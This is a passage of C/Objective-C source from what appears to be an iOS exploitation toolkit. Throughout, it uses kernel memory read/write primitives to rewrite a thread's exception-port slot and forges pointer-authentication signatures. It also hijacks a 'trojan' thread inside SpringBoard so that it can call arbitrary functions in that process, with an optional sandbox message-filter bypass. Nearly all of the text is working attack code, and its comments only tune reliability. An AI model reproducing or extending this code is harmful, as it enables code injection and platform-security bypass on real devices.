            if (kread64(addr + 0x18) == expectMask ||
                kread64(addr + 0x10) == expectMask) {
                if (outPath) *outPath = 3;
                return addr;
            }
        }
    }
    return 0;
}

bool set_exception_port_on_thread(mach_port_t exceptionPort, uint64_t currThread, bool useMigFilterBypass) {
    bool success = false;

    void* thread_set_exception_ports_addr = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    void* pthread_exit_addr = dlsym(RTLD_DEFAULT, "pthread_exit");
    if (!thread_set_exception_ports_addr || !pthread_exit_addr) {
        printf("[%s:%d] missing thread_set_exception_ports/pthread_exit symbols\n",
               __FUNCTION__, __LINE__);
        return false;
    }
    if (!is_kaddr_valid(currThread)) {
        printf("[%s:%d] invalid target thread %#llx\n",
               __FUNCTION__, __LINE__, currThread);
        return false;
    }
    if (terminus_is_active() && !rc_disable_user_jop(currThread)) {
        printf("[%s:%d] failed to update thread flags for %#llx\n",
               __FUNCTION__, __LINE__, currThread);
        return false;
    }
    if (!g_RC_dummyThreadMach || !is_kaddr_valid(g_RC_dummyThreadAddr)) {
        printf("[%s:%d] dummy thread unavailable mach=0x%x addr=%#llx\n",
               __FUNCTION__, __LINE__, g_RC_dummyThreadMach, g_RC_dummyThreadAddr);
        return false;
    }

    pthread_t pthread = NULL;
    int createErr = pthread_create_suspended_np(&pthread, NULL,
        (void *(*)(void *))thread_set_exception_ports_addr, NULL);
    if (createErr != 0 || !pthread) {
        printf("[%s:%d] pthread_create_suspended_np failed err=%d thread=%p\n",
               __FUNCTION__, __LINE__, createErr, pthread);
        return false;
    }
    pthread_detach(pthread);

    mach_port_t machThread = pthread_mach_thread_np(pthread);
    if (!machThread) {
        printf("[%s:%d] pthread_mach_thread_np returned null for helper thread\n",
               __FUNCTION__, __LINE__);
        pthread_cancel(pthread);
        return false;
    }
    uint64_t machThreadAddr = task_get_ipc_port_kobject(task_self(), machThread);
    if (!is_kaddr_valid(machThreadAddr)) {
        printf("[%s:%d] failed to resolve helper thread kobject mach=0x%x addr=%#llx\n",
               __FUNCTION__, __LINE__, machThread, machThreadAddr);
        pthread_cancel(pthread);
        mach_port_deallocate(mach_task_self_, machThread);
        return false;
    }

    if(useMigFilterBypass) {
        mig_bypass_monitor_threads(g_RC_selfThreadAddr, machThreadAddr);
    }

    arm_thread_state64_internal state;
    memset(&state, 0, sizeof(state));
    mach_msg_type_number_t count = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(machThread, ARM_THREAD_STATE64,
                                        (thread_state_t)&state, &count);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] thread_get_state failed: 0x%x (%s)\n",
               __FUNCTION__, __LINE__, kr, mach_error_string(kr));
        pthread_cancel(pthread);
        mach_port_deallocate(mach_task_self_, machThread);
        return false;
    }

    uint64_t diver = 0;
    diver = (uint64_t)state.__flags & __DARWIN_ARM_THREAD_STATE64_USER_DIVERSIFIER_MASK;

    arm_thread_state64_set_pc_fptr(state, thread_set_exception_ports_addr);
    arm_thread_state64_set_lr_fptr(state, pthread_exit_addr);

    uint64_t exceptionMask = EXC_MASK_GUARD |
                             EXC_MASK_BAD_ACCESS |
                             EXC_MASK_BAD_INSTRUCTION |
                             EXC_MASK_BREAKPOINT |
                             EXC_MASK_ARITHMETIC;

    state.__x[0] = g_RC_dummyThreadMach;
    state.__x[1] = exceptionMask;
    state.__x[2] = exceptionPort;
    state.__x[3] = EXCEPTION_STATE | MACH_EXCEPTION_CODES;
    state.__x[4] = ARM_THREAD_STATE64;

    if(useMigFilterBypass)
        usleep(100000);

    if (!thread_set_state_wrapper(machThread, machThreadAddr,
                                  (arm_thread_state64_internal *)&state))
    {
        pthread_cancel(pthread);
        mach_port_deallocate(mach_task_self_, machThread);
        return false;
    }

    if(useMigFilterBypass)
        usleep(100000);

    uint32_t dummyOrigMutex = thread_get_mutex(g_RC_dummyThreadAddr);
    thread_set_mutex(g_RC_dummyThreadAddr, g_RC_selfThreadCtid);

    if (!thread_resume_wrapper(machThread))
    {
        thread_set_mutex(g_RC_dummyThreadAddr, (dummyOrigMutex != g_RC_selfThreadCtid) ? dummyOrigMutex : 0x40000000U);
        pthread_cancel(pthread);
        mach_port_deallocate(mach_task_self_, machThread);
        return false;
    }

    int findPath = 0;
    for (int i = 0; i < 10; i++)
    {
        static const useconds_t troWaitUS[] = {25000, 50000, 100000, 200000};
        usleep(troWaitUS[i < 3 ? i : 3]);

        uint64_t kstack = thread_get_kstackptr(machThreadAddr);
        if (!is_kaddr_valid(kstack)) {
            printf("[%s:%d] Failed to get valid kstack (%#llx). Retry...\n",
                   __FUNCTION__, __LINE__, kstack);
            continue;
        }

        uint64_t kernelSP = terminus_is_active()
            ? kread_ptr(kstack + off_arm_kernel_saved_state_sp)
            : kread64(kstack + off_arm_kernel_saved_state_sp);
        if (!is_kaddr_valid(kernelSP)) {
            printf("[%s:%d] Failed to get valid SP (%#llx). Retry...\n",
                   __FUNCTION__, __LINE__, kernelSP);
            continue;
        }
        usleep(100);

        uint64_t needleVal = g_RC_dummyThreadTro;
        uint64_t slotAddr = 0;
        findPath = 0;

        if (terminus_is_active()) {
            slotAddr = rc_find_tro_slot_terminus(kstack, kernelSP, needleVal, exceptionMask, &findPath);
            if (!slotAddr) {
                printf("[%s:%d] Couldn't find g_RC_dummyThreadTro (Terminus)\n", __FUNCTION__, __LINE__);
                continue;
            }
        } else {
            uint64_t pageBase = trunc_page(kernelSP) + 0x3000ULL;
            if (!is_kaddr_valid(pageBase)) {
                printf("[%s:%d] invalid helper stack probe page %#llx\n",
                       __FUNCTION__, __LINE__, pageBase);
                continue;
            }
            char dataBuff[0x1000];
            memset(dataBuff, 0, 0x1000);
            kreadbuf(pageBase, &dataBuff, 0x1000);

            void *match = memmem(dataBuff, 0x1000, &needleVal, sizeof(needleVal));
            if (!match) {
                printf("[%s:%d] Couldn't find g_RC_dummyThreadTro\n", __FUNCTION__, __LINE__);
                continue;
            }
            size_t foundOffset = (size_t)((uint8_t *)match - (uint8_t *)dataBuff);
            uint64_t found = (uint64_t)foundOffset + 0x3000;
            memset(dataBuff, 0, 0x1000);

            bool correctTro = false;
            uint64_t checkAddr = trunc_page(kernelSP) + found + 0x18ULL;
            uint64_t checkVal  = kread64(checkAddr);

            uint64_t checkAddr2 = trunc_page(kernelSP) + found + 0x10ULL;   // on iPad 7(arm64)/18.3.2, offsets may be different
            uint64_t checkVal2  = kread64(checkAddr2);

            if (checkVal == exceptionMask || checkVal2 == exceptionMask) {
                correctTro = true;
            } else {
                printf("[%s:%d] Wrong tro (%#llx/%#llx != %#llx). Retry...\n",
                       __FUNCTION__, __LINE__, checkVal, checkVal2, exceptionMask);
                continue;
            }
            if (found && correctTro) {
                slotAddr = trunc_page(kernelSP) + found;
            }
        }

        if (slotAddr) {
            if (thread_get_task(currThread) == g_RC_taskAddr) {
                uint64_t tro = thread_get_t_tro(currThread);
                if (!is_kaddr_valid(tro)) {
                    printf("[%s:%d] target thread tro invalid %#llx\n",
                           __FUNCTION__, __LINE__, tro);
                    continue;
                }
                uint64_t slotNow = kread64(slotAddr);
                if (slotNow != g_RC_dummyThreadTro &&
                    terminus_canonicalize_ptr(slotNow) != terminus_canonicalize_ptr(g_RC_dummyThreadTro)) {
                    printf("[%s:%d] tro slot drifted pre-write got=%#llx want=%#llx\n",
                           __FUNCTION__, __LINE__, slotNow, g_RC_dummyThreadTro);
                    continue;
                }
                if (rc_patch_tro_slot(slotAddr, g_RC_dummyThreadTro, tro)) {
                    success = true;
                    break;
                }
            } else {
                printf("[%s:%d] got empty tro, skip writing\n", __FUNCTION__, __LINE__);
            }
        } else {
            NSLog(@"[%s:%d] didnt find tro for 0x%llx", __FUNCTION__, __LINE__, (uint64_t)currThread);
        }
    }

    uint32_t blockedMtx0 = thread_get_mutex(g_RC_dummyThreadAddr);
    uint32_t blockedMtx4 = kread32(g_RC_dummyThreadAddr + off_thread_mutex_lck_mtx_data + 4);
    uint32_t unlockVal = (dummyOrigMutex != g_RC_selfThreadCtid) ? dummyOrigMutex : 0x40000000U;
    if ((blockedMtx0 & 0x3fffffffU) == g_RC_selfThreadCtid &&
        (blockedMtx0 & 0x40000000U) != 0) {
        unlockVal = blockedMtx0 & 0x40000000U;
    }
    thread_set_mutex(g_RC_dummyThreadAddr, unlockVal);

    // thread_suspend + thread_resume directly lock and unlock dummyThread's mutex
    // (thread_hold/thread_release -> turnstile_wakeup) while keeping its suspend
    // count balanced, without invoking MACF/AMFI or task_lock (which causes an
    // AB-BA lock inversion against concurrent task_policy_set callers).
    kern_return_t krWake = thread_suspend(g_RC_dummyThreadMach);
    if (krWake == KERN_SUCCESS) {
        kern_return_t krResume = thread_resume(g_RC_dummyThreadMach);
        if (krResume != KERN_SUCCESS) {
            krWake = krResume;
        }
    }

    int helperExited = 0;
    int wakeWaitedMS = 0;
    if (off_thread_machine_kstackptr != 0) {
        for (int attempt = 0; attempt < 2 && !helperExited; attempt++) {
            if (attempt > 0) {
                uint32_t retryMtx0 = thread_get_mutex(g_RC_dummyThreadAddr);
                if ((retryMtx0 & 0x3fffffffU) == g_RC_selfThreadCtid &&
                    (retryMtx0 & 0x40000000U) != 0) {
                    thread_set_mutex(g_RC_dummyThreadAddr, retryMtx0 & 0x40000000U);
                }
                if (thread_suspend(g_RC_dummyThreadMach) == KERN_SUCCESS) {
                    (void)thread_resume(g_RC_dummyThreadMach);
                }
            }
            for (int ms = 0; ms < 200; ms += 5) {
                uint64_t hks = thread_get_kstackptr(machThreadAddr);
                if (!is_kaddr_valid(hks)) {
                    helperExited = 1;
                    wakeWaitedMS = attempt * 200 + ms;
                    break;
                }
                usleep(5000);
            }
        }
        uint32_t postMtx0 = thread_get_mutex(g_RC_dummyThreadAddr);
        uint32_t postMtx4 = kread32(g_RC_dummyThreadAddr + off_thread_mutex_lck_mtx_data + 4);
        RC_DIAG("tro-wake ok=%d path=%d mtx=%x->%x->%x m4=%x/%x ctid=%x kr=0x%x exit=%d(%dms)",
                (int)success, findPath, blockedMtx0, unlockVal, postMtx0,
                blockedMtx4, postMtx4, g_RC_selfThreadCtid, krWake, helperExited, wakeWaitedMS);
    } else if (!useMigFilterBypass) {
        usleep(50000);
    }

    if (useMigFilterBypass)
        usleep(100000);

    mach_port_deallocate(mach_task_self_, machThread);
    return success;
}

void sign_state(uint64_t signingThread, arm_thread_state64_internal *state, uint64_t pc, uint64_t lr)
{
    reap_dead_port_names_if_needed("sign_state");

    if (rc_thread_has_disabled_user_jop(signingThread)) {
        state->__flags = 0;
        if (pc) state->__pc = pc;
        if (lr) state->__lr = lr;
        return;
    }

    if(gIsPACSupported) {
        uint64_t diver = 0;
        diver = (uint64_t)state->__flags & __DARWIN_ARM_THREAD_STATE64_USER_DIVERSIFIER_MASK;
        uint64_t discPC = ptrauth_blend_discriminator_wrapper(diver, ptrauth_string_discriminator_special("pc"));
        uint64_t discLR = ptrauth_blend_discriminator_wrapper(diver, ptrauth_string_discriminator_special("lr"));

        if (pc) {
            uint32_t flags = state->__flags;
            flags &= ~__DARWIN_ARM_THREAD_STATE64_FLAGS_KERNEL_SIGNED_PC;
            state->__flags = flags;
            state->__pc = remote_pac(signingThread, pc, discPC);
        }
        if (lr) {
            uint32_t flags = state->__flags;
            flags &= ~(__DARWIN_ARM_THREAD_STATE64_FLAGS_KERNEL_SIGNED_LR |
                       __DARWIN_ARM_THREAD_STATE64_FLAGS_IB_SIGNED_LR);
            state->__flags = flags;
            state->__lr = remote_pac(signingThread, lr, discLR);
        }
        return;
    }

    if(!gIsPACSupported) {
        if (pc) state->__pc = pc;
        if (lr) state->__lr = lr;
    }
}

static bool rc_signed_state_valid(uint64_t signerThread,
                                  const arm_thread_state64_internal *st,
                                  uint64_t rawPC,
                                  uint64_t rawLR)
{
    if (!gIsPACSupported) return true;
    if (!st || !st->__pc || st->__pc == (uint64_t)-1 ||
        !st->__lr || st->__lr == (uint64_t)-1) {
        return false;
    }
    if (!rc_thread_has_disabled_user_jop(signerThread)) {
        if ((rawPC && st->__pc == native_strip(rawPC)) ||
            (rawLR && st->__lr == native_strip(rawLR))) {
            return false;
        }
    }
    return true;
}

static kern_return_t rc_reply_original_state_kr(uint64_t threadAddr,
                                                ExceptionMessage *exc,
                                                const arm_thread_state64_internal *origState)
{
    arm_thread_state64_internal replyState = origState ? *origState : exc->threadState;
    replyState.__flags = exc->threadState.__flags;
    bool stripOriginal = rc_thread_has_disabled_user_jop(threadAddr);
    uint64_t restorePC = stripOriginal ? native_strip(replyState.__pc) : replyState.__pc;
    uint64_t restoreLR = stripOriginal ? native_strip(replyState.__lr) : replyState.__lr;
    sign_state(threadAddr, &replyState, restorePC, restoreLR);
    rc_prepare_exception_reply(threadAddr);
    return reply_with_state_kr(exc, &replyState);
}

bool remote_call_current_success(void)
{
    return g_RC_success;
}

int remote_call_current_pid(void)
{
    return g_RC_pid;
}

bool remote_call_uses_vphone_bridge(void)
{
    return g_RC_vphoneBridge;
}

int remote_call_set_stable_timeout_floor_ms(int timeoutMS)
{
    int previous = g_RC_stableExceptionTimeoutFloorMS > 0 ? g_RC_stableExceptionTimeoutFloorMS : 10000;
    g_RC_stableExceptionTimeoutFloorMS = timeoutMS > 0 ? timeoutMS : 10000;
    return previous;
}

uint64_t do_remote_call_temp(int timeout, const char *name,
    uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
    uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7)
{
    pthread_once(&g_universal_ipc_mutex_once, init_universal_mutex);
    pthread_mutex_lock(&g_universal_ipc_mutex);
    // A crossing poisoned by an earlier wait2 timeout still has a live thread
    // behind it whose sentinel nobody reaped. Hijacking it now would resume it
    // with a state from a different call, which is the way SpringBoard ends up
    // executing an address nobody chose. Refuse rather than compound it.
    if (g_RC_crossingPoisoned) {
        RC_DIAG("temp/%s refused: crossing poisoned by an earlier wait2 timeout", name ?: "?");
        pthread_mutex_unlock(&g_universal_ipc_mutex);
        return 0;
    }
    uint64_t res = do_remote_call_temp_internal(timeout, name, x0, x1, x2, x3, x4, x5, x6, x7);
    pthread_mutex_unlock(&g_universal_ipc_mutex);
    return res;
}

// dlsym(RTLD_DEFAULT, name) used to run on every single crossing, on both the
// stable and the temp path. It takes dyld's global lock and walks the export
// trie of every loaded image, and a publish makes 8 to 18 crossings, so it was
// paid eight to eighteen times a frame to look up the same four or five names
// over and over. The overlay only ever calls CGPathCreateMutable,
// CGPathAddRects, CGPathAddLines, CGPathRelease, malloc and free.
//
// [SB-CALL] is what makes the size of that visible. Its w1, pac and w2 timers
// start after this line, so dlsym was never inside them; it fell into rest,
// which read 2.2ms per call against 0.33ms of measured transport.
//
// The selector and class caches in remote_objc.m are keyed by target pid,
// because a selector value is a property of the target. A C symbol is a
// property of this process, so this one needs no pid and no invalidation: the
// address dlsym returns is valid for the life of the process. Like those
// caches, it is a flat array with a rolling index and no eviction policy, at 48
// entries, which is more than twice what the whole drawing path needs.
#define RC_LSYM_SLOTS 48
#define RC_LSYM_NAMELEN 64
static struct { char name[RC_LSYM_NAMELEN]; uint64_t addr; } g_lsymCache[RC_LSYM_SLOTS];
static int g_lsymNext = 0;
static pthread_mutex_t g_lsymLock = PTHREAD_MUTEX_INITIALIZER;

static uint64_t rc_local_sym(const char *name) {
    if (!name) return 0;
    pthread_mutex_lock(&g_lsymLock);
    for (int i = 0; i < RC_LSYM_SLOTS; i++) {
        if (g_lsymCache[i].addr && strcmp(g_lsymCache[i].name, name) == 0) {
            uint64_t a = g_lsymCache[i].addr;
            pthread_mutex_unlock(&g_lsymLock);
            return a;
        }
    }
    pthread_mutex_unlock(&g_lsymLock);

    // Missed, so resolve outside the lock. dlsym can be slow and holding the
    // lock across it would serialise every crossing behind it.
    const uint64_t addr = native_strip((uint64_t)dlsym(RTLD_DEFAULT, name));
    if (addr) {
        pthread_mutex_lock(&g_lsymLock);
        strncpy(g_lsymCache[g_lsymNext].name, name, RC_LSYM_NAMELEN - 1);
        g_lsymCache[g_lsymNext].name[RC_LSYM_NAMELEN - 1] = '\0';
        g_lsymCache[g_lsymNext].addr = addr;
        g_lsymNext = (g_lsymNext + 1) % RC_LSYM_SLOTS;
        pthread_mutex_unlock(&g_lsymLock);
    }
    return addr;
}

uint64_t do_remote_call_temp_internal(int timeout, const char *name,
    uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
    uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7)
{
    int floorTimeout = g_RC_stableExceptionTimeoutFloorMS > 0 ? g_RC_stableExceptionTimeoutFloorMS : 10000;
    int newTimeout = (floorTimeout > timeout) ? floorTimeout : timeout;
    uint64_t pcAddr = rc_local_sym(name);

    ExceptionMessage exc;
    if (!wait_exception(g_RC_firstExceptionPort, &exc, newTimeout, false)) {
        RC_FAIL_DIAG("temp/%s wait1 MISS timeout=%d", name ?: "?", newTimeout);
        RC_DIAG("temp/%s wait1 MISS timeout=%d (missed creator 0x101 → likely SIGBUS 0x201)",
                name ?: "?", newTimeout);
        g_RC_crossingPoisoned = true;
        g_RC_success = false;
        return 0;
    }
    RC_DIAG("temp/%s wait1 PC=0x%llx LR=0x%llx exc=%u id=%d flags=0x%x code=0x%llx/0x%llx opts=[0x%x,0x%x] (expect 0x101)",
            name ?: "?",
            (unsigned long long)native_strip(exc.threadState.__pc),
            (unsigned long long)native_strip(exc.threadState.__lr),
            (unsigned)exc.exception,
            (int)exc.Head.msgh_id,
            (unsigned)exc.threadState.__flags,
            (unsigned long long)exc.codeFirst,
            (unsigned long long)exc.codeSecond,
            (g_RC_threadList.count > 0) ? (unsigned)thread_get_options(g_RC_threadList[0].unsignedLongLongValue) : 0u,
            (g_RC_threadList.count > 1) ? (unsigned)thread_get_options(g_RC_threadList[1].unsignedLongLongValue) : 0u);

    // Never reply onto a state that isn't a live faulted thread. Replying with
    // a real function pointer + FAKE_LR onto a bogus state resumes a thread
    // with sp=0 and gets the *target process* SIGKILLed
    // (SpringBoard IPS 2026-09-26 06:21:04, CODESIGNING "Invalid Page").
    if (!exception_state_is_sane(&exc)) {
        RC_FAIL_DIAG("temp/%s wait1 non-live pc=0x%llx sp=0x%llx fl=0x%x",
                     name ?: "?",
                     (unsigned long long)native_strip(exc.threadState.__pc),
                     (unsigned long long)native_strip(exc.threadState.__sp),
                     (unsigned)exc.flavor);
        RC_DIAG("temp/%s wait1 REJECT non-live state (pc=0x%llx sp=0x%llx flavor=%u) — not replying",
                name ?: "?",
                (unsigned long long)native_strip(exc.threadState.__pc),
                (unsigned long long)native_strip(exc.threadState.__sp),
                (unsigned)exc.flavor);
        g_RC_crossingPoisoned = true;
        g_RC_success = false;
        return 0;
    }

    uint64_t wait1PC = native_strip(exc.threadState.__pc);
    if (wait1PC != FAKE_PC_TROJAN_CREATOR && wait1PC != FAKE_LR_TROJAN_CREATOR) {
        RC_FAIL_DIAG("temp/%s ABORT wait1 pc=0x%llx", name ?: "?", (unsigned long long)wait1PC);
        RC_DIAG("temp/%s ABORT unexpected wait1 PC=0x%llx — replying unchanged",
                name ?: "?", (unsigned long long)wait1PC);
        for (NSNumber *t in g_RC_threadList) {
            clear_guard_exception(t.unsignedLongLongValue);
        }
        (void)rc_reply_original_state_kr(g_RC_trojanThreadAddr, &exc, &exc.threadState);
        g_RC_creatorParkAbortedUnchanged = true;
        g_RC_success = false;
        return 0;
    }

    const uint32_t w1Fl = (uint32_t)exc.threadState.__flags;
    const uint32_t w1Cpsr = (uint32_t)exc.threadState.__cpsr;
    exc.threadState.__x[0] = x0;
    exc.threadState.__x[1] = x1;
    exc.threadState.__x[2] = x2;
    exc.threadState.__x[3] = x3;
    exc.threadState.__x[4] = x4;
    exc.threadState.__x[5] = x5;
    exc.threadState.__x[6] = x6;
    exc.threadState.__x[7] = x7;
    sign_state(g_RC_trojanThreadAddr, &exc.threadState, pcAddr, FAKE_LR_TROJAN_CREATOR);
    if (!rc_signed_state_valid(g_RC_trojanThreadAddr, &exc.threadState, pcAddr, FAKE_LR_TROJAN_CREATOR)) {
        RC_FAIL_DIAG("temp/%s pac fail pc=0x%llx lr=0x%llx",
                     name ?: "?",
                     (unsigned long long)exc.threadState.__pc,
                     (unsigned long long)exc.threadState.__lr);
        RC_DIAG("temp/%s remote_pac failed (pc=0x%llx lr=0x%llx) — restoring unchanged",
                name ?: "?",
                (unsigned long long)exc.threadState.__pc,
                (unsigned long long)exc.threadState.__lr);
        (void)rc_reply_original_state_kr(g_RC_trojanThreadAddr, &exc, &g_RC_originalState);
        g_RC_creatorParkAbortedUnchanged = true;
        g_RC_crossingPoisoned = true;
        g_RC_success = false;
        return 0;
    }
    rc_prepare_exception_reply(g_RC_trojanThreadAddr);
    reply_with_state(&exc, &exc.threadState);

    // Only the cleanup spelling skips the wait here. The temp path runs on the
    // hijacked thread during init, and its crossings are not mixed with the
    // synthetic thread's, so there is nothing to gain from skipping the wait
    // and a lot to lose: the trojan thread is the one the restore depends on.
    if (timeout == RC_TIMEOUT_CLEANUP) {
        printf("[%s:%d] Trojan thread cleanup\n", __FUNCTION__, __LINE__);
        return 0;
    }

    ExceptionMessage exc2;
    if (!wait_exception(g_RC_firstExceptionPort, &exc2, newTimeout, false)) {
        RC_FAIL_DIAG("temp/%s wait2 MISS", name ?: "?");
        RC_DIAG("temp/%s wait2 MISS (RET to FAKE_LR 0x201 uncaught?)", name ?: "?");
        g_RC_crossingPoisoned = true;
        g_RC_success = false;
        return 0;
    }
    uint64_t wait2PC = native_strip(exc2.threadState.__pc);
    RC_DIAG("temp/%s wait2 PC=0x%llx LR=0x%llx ret=0x%llx",
            name ?: "?",
            (unsigned long long)wait2PC,
            (unsigned long long)native_strip(exc2.threadState.__lr),
            (unsigned long long)exc2.threadState.__x[0]);
    if (wait2PC != FAKE_LR_TROJAN_CREATOR && wait2PC != FAKE_PC_TROJAN_CREATOR) {
        RC_FAIL_DIAG("temp/%s fault pc=0x%llx code=0x%llx",
                     name ?: "?",
                     (unsigned long long)wait2PC,
                     (unsigned long long)exc2.codeSecond);
        if (name && strcmp(name, "pthread_create_suspended_np") == 0) {
            g_RC_preferBorrowedCallThread = true;
        }
        (void)rc_reply_original_state_kr(g_RC_trojanThreadAddr, &exc2, &g_RC_originalState);
        if (g_RC_trojanOrigFlagsValid &&
            g_RC_trojanOrigFlagsThread == g_RC_trojanThreadAddr &&
            off_thread_machine_flags != 0 &&
            is_kaddr_valid(g_RC_trojanThreadAddr)) {
            kwrite32(g_RC_trojanThreadAddr + off_thread_machine_flags, g_RC_trojanOrigFlags);
            g_RC_trojanOrigFlagsValid = false;
            g_RC_trojanOrigFlagsThread = 0;
        }
        g_RC_creatorParkAbortedUnchanged = true;
        g_RC_crossingPoisoned = true;
        g_RC_success = false;
        return 0;
    }
    uint64_t retValue = exc2.threadState.__x[0];
    rc_prepare_exception_reply(g_RC_trojanThreadAddr);
    reply_with_state(&exc2, &exc2.threadState);
    if (remote_call_should_log_result(name, false))
        printf("[%s:%d] %s func's retValue = 0x%llx(%llu)\n", __FUNCTION__, __LINE__, name, retValue, retValue);
    if(strcmp(name, "getpid") == 0 && retValue == 0) {
        printf("[%s:%d] getpid failed\n", __FUNCTION__, __LINE__);
        g_RC_success = false;
    }
    return retValue;
}

uint64_t do_remote_call_stable(int timeout, const char *name,
    uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
    uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7)
{
    pthread_once(&g_universal_ipc_mutex_once, init_universal_mutex);
    pthread_mutex_lock(&g_universal_ipc_mutex);
    uint64_t res = 0;
    if (g_RC_vphoneBridge) {
        // RC_TIMEOUT_CLEANUP skips the call entirely: the thread is being
        // killed. RC_TIMEOUT_NORET still makes the call, it just does not read
        // the return value, so it must not be skipped here.
        if (timeout != RC_TIMEOUT_CLEANUP)
            res = rc_vphone_bridge_call(2, 0, name, x0, x1, x2, x3, x4, x5, x6, x7);
        pthread_mutex_unlock(&g_universal_ipc_mutex);
        return res;
    }

    // Same refusal as do_remote_call_temp, and it has to be here too: this is the
    // entry every publish goes through once an extra thread exists. The
    // vphoneBridge branch above is the one case with no trojan thread to poison, so
    // the latch is necessarily clear there.
    if (g_RC_crossingPoisoned) {
        RC_FAIL_DIAG("stable/%s crossingPoisoned", name ?: "?");
        RC_DIAG("stable/%s refused: crossing poisoned by an earlier wait2 timeout", name ?: "?");
        g_RC_success = false;
        pthread_mutex_unlock(&g_universal_ipc_mutex);
        return 0;
    }

    if (!g_RC_creatingExtraThread) {
        res = do_remote_call_temp_internal(timeout, name, x0, x1, x2, x3, x4, x5, x6, x7);
        pthread_mutex_unlock(&g_universal_ipc_mutex);
        return res;
    }

    // MUST strip PAC bits from local dlsym before remote_pac re-signs for the
    // target thread. Leaving a locally-signed pointer here makes remote_pac
    // produce a bad LR/PC; SpringBoard then RET to raw FAKE_LR 0x401 without
    // our exception port catching it → SIGBUS 0x401 (seen in IPS).
    uint64_t pcAddr = rc_local_sym(name);
    if (!pcAddr) {
        RC_FAIL_DIAG("stable/%s missing sym", name ?: "?");
        printf("[%s:%d] Unable to find symbol: %s\n", __FUNCTION__, __LINE__, name);
        g_RC_success = false;
        pthread_mutex_unlock(&g_universal_ipc_mutex);
        return 0;
    }
    res = do_remote_call_stable_addr_internal(timeout, pcAddr, name, x0, x1, x2, x3, x4, x5, x6, x7);
    pthread_mutex_unlock(&g_universal_ipc_mutex);
    return res;
}

uint64_t do_remote_call_stable_addr(int timeout, uint64_t pcAddr, const char *name,
    uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
    uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7)
{
    pthread_once(&g_universal_ipc_mutex_once, init_universal_mutex);
    pthread_mutex_lock(&g_universal_ipc_mutex);
    // The other two entry points refuse when the crossing is poisoned and this one
    // did not, which is a hole in the latch rather than a deliberate exemption.
    if (g_RC_crossingPoisoned) {
        RC_DIAG("stable-addr/%s refused: crossing poisoned by an earlier wait2 timeout",
                name ?: "?");
        pthread_mutex_unlock(&g_universal_ipc_mutex);
        return 0;
    }
    uint64_t res = do_remote_call_stable_addr_internal(timeout, pcAddr, name, x0, x1, x2, x3, x4, x5, x6, x7);
    pthread_mutex_unlock(&g_universal_ipc_mutex);
    return res;
}

// A wait2 timeout means the trojan thread was resumed with LR = FAKE_LR_TROJAN,
// which is 0x401, and its sentinel return has not come back yet. Returning failure
// and walking away leaves two possibilities undifferentiated: the remote function
// was merely slow and the fault is still coming with nobody there to read it, or
// the fault arrived and something else consumed it.
//
// Either way the crossing is out of step with the port queue. The next call waits
// on firstExceptionPort for the exception its own reply will produce, but the queue
// holds this call's leftovers, so it hijacks the thread with a state belonging to a
// different call. That is how a thread comes to execute an address nobody picked,
// and the resulting fault is not a sentinel, so the port that catches sentinels
// does not recognise it and SpringBoard takes an unhandled EXC_BAD_ACCESS. The
// three crash reports from this machine are exactly that shape: PC = LR = 0x401 in
// the injected image, which is this design's own sentinel, arriving uncaught.
//
// So reap the late exception if it is merely late and put the thread back on the
// canonical park -- the same FAKE_PC_TROJAN state init parks in, which re-faults at
// 0x301 and blocks, and blocked-on-a-sentinel is the resting state every later
// crossing expects to find.
//
// Returning false is not fatal on its own. The ports stay armed either way, so a
// sentinel fault that turns up late is still caught rather than escalated.
static bool rc_resync_trojan_after_wait2_timeout(const char *name)
{
    ExceptionMessage late;
    // Deliberately short. This runs on a path that already burned newTimeout while
    // holding the IPC mutex, and another long wait would stall every publisher.
    if (!wait_exception(g_RC_secondExceptionPort, &late, 2000, false)) {
        RC_DIAG("resync/%s no late exception, thread left on its sentinel (ports stay armed)",
                name ?: "?");
        return false;
    }
    // Replying with the state unchanged re-runs the faulting instruction and spins.
    // Replying with the park re-faults at 0x301 and the thread blocks there.
    // {} rather than {0}: -Wmissing-braces is an error under this gate's flags,
    // and the two existing park initialisers in this file are why it is tolerated
    // at all. Not adding a third.
    arm_thread_state64_internal park = {};
    park.__sp    = g_RC_originalState.__sp;
    park.__fp    = g_RC_originalState.__fp;
    park.__flags = late.threadState.__flags;
    uint64_t parkSigner = rc_thread_has_disabled_user_jop(g_RC_callThreadAddr)
        ? g_RC_callThreadAddr
        : g_RC_trojanThreadAddr;
    sign_state(parkSigner, &park, FAKE_PC_TROJAN, FAKE_LR_TROJAN);
    rc_prepare_exception_reply(g_RC_callThreadAddr);
    reply_with_state(&late, &park);
    RC_DIAG("resync/%s reparked at 0x301 after wait2 timeout", name ?: "?");
    return true;
}

uint64_t do_remote_call_stable_addr_internal(int timeout, uint64_t pcAddr, const char *name,
    uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
    uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7)
{
    if (g_RC_vphoneBridge) {
        if (timeout == RC_TIMEOUT_CLEANUP) return 0;
        if (rc_vphone_bridge_unsafe_addr_call_name(name)) {
            printf("[VPHONE-BRIDGE] blocked unsafe addr-call name=%s addr=%#llx\n",
                   name ?: "(null)", pcAddr);
            g_RC_success = false;
            return 0;
        }
        return rc_vphone_bridge_call(3, pcAddr, name, x0, x1, x2, x3, x4, x5, x6, x7);
    }

    if (!g_RC_creatingExtraThread)
        return 0;

    if (!pcAddr) {
        printf("[%s:%d] NULL function pointer: %s\n", __FUNCTION__, __LINE__, name ?: "(addr-call)");
        g_RC_success = false;
        return 0;
    }
    // Addr-call sites may pass a still-signed pointer; strip before re-sign.
    pcAddr = native_strip(pcAddr);
    int floorTimeout = g_RC_stableExceptionTimeoutFloorMS > 0 ? g_RC_stableExceptionTimeoutFloorMS : 10000;
    int newTimeout = (floorTimeout > timeout) ? floorTimeout : timeout;

    ExceptionMessage exc;
    // The wait1 begin and wait1 caught traces used to be unconditional NSLogs
    // here, and the wait2 pair had the same two. One successful call printed
